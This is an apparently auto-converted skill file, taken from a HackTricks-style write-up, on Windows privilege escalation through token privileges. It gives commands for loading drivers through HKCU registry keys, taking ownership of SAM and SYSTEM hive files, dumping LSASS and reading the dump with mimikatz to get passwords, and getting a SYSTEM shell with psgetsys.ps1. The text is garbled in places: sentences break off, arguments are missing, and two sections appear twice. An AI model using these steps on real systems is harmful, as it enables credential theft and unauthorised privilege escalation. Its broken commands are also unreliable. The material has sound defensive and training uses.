---
id: challenge-abusing-tokens-d21dad
name: Abusing Tokens
description: If you don't know what are Windows Access Tokens read this page before continuing: {% content-ref url="../access-tokens.md" %} access-tokens.md {% endcontent-ref %} Maybe you could be able to escalate privileges abusing the tokens you already have
category: forensics
triggers: [abusing tokens, memory_forensics, unknown, abusing, tokens]
tools: [python, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-c571253d112e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Abusing Tokens

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c571253d112e.json` (`TECH-CF3D220B9CFC96E2`)
**Source validation:** `imported`

## When to use

- Abusing Tokens
- memory_forensics
- Unknown

## Steps

### 1. SeLoadDriverPrivilege

Thi privilege allows to load and unload device drivers with the creation of a registry entry with specific values for ImagePath and Type. Since direct write access to HKLM (HKEY_LOCAL_MACHINE) is restricted, HKCU (HKEY_CURRENT_USER) must be utilized instead. However, to make HKCU recognizable to the kernel for driver configuration, a specific path must be followed. This path is \Registry\User\\System\CurrentControlSet\Services\DriverName, where is the Relative Identifier of the current user. Ins

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

### 2. SeTakeOwnershipPrivilege

This is similar to to SeRestorePrivilege. Its primary function allows a process to assume ownership of an object, circumventing the requirement for explicit discretionary access through the provision of WRITE_OWNER access rights. The process involves first securing ownership of the intended registry key for writing purposes, then altering the DACL to enable write operations.

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant :F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### 3. Dump memory

You could use ProcDump from the SysInternals Suite to capture the memory of a process. Specifically, this can apply to the Local Security Authority Subsystem Service (LSASS) process, which is responsible for storing user credentials once a user has successfully logged into a system. You can then load this dump in mimikatz to obtain passwords: Documented artifact: mimikatz.exe mimikatz # log mimikatz # sekurlsa::minidump lsass.dmp mimikatz # sekurlsa::logonpasswords

### 4. RCE

If you want to get a NT SYSTEM shell you could use: SeDebugPrivilege-Exploit (C++) SeDebugPrivilegePoC (C#) psgetsys.ps1 (Powershell Script)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(,)
```

### 5. Check privileges

The tokens that appear as Disabled can be enable, you you actually can abuse _Enabled_ and _Disabled_ tokens.

**Expected:** whoami /priv

### 6. Enable All the tokens

If you have tokens disables, you can use the script EnableAllTokenPrivs.ps1 to enable all the tokens: Or the script embed in this post.

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

### 7. SeLoadDriverPrivilege

This privilege allows to load and unload device drivers with the creation of a registry entry with specific values for ImagePath and Type. Since direct write access to HKLM (HKEY\_LOCAL\_MACHINE) is restricted, HKCU (HKEY\_CURRENT\_USER) must be utilized instead. However, to make HKCU recognizable to the kernel for driver configuration, a specific path must be followed. This path is \Registry\User\\System\CurrentControlSet\Services\DriverName, where is the Relative Identifier of the current user

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

### 8. SeTakeOwnershipPrivilege

This is similar to to SeRestorePrivilege. Its primary function allows a process to assume ownership of an object, circumventing the requirement for explicit discretionary access through the provision of WRITE\_OWNER access rights. The process involves first securing ownership of the intended registry key for writing purposes, then altering the DACL to enable write operations.

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant :F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

## Placeholders to review

`HKEY_CURRENT_USER`, `KEY_WRITE`, `REG_SZ`, `REG_DWORD`, `WINDIR`, `PID`, `SYSTEM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
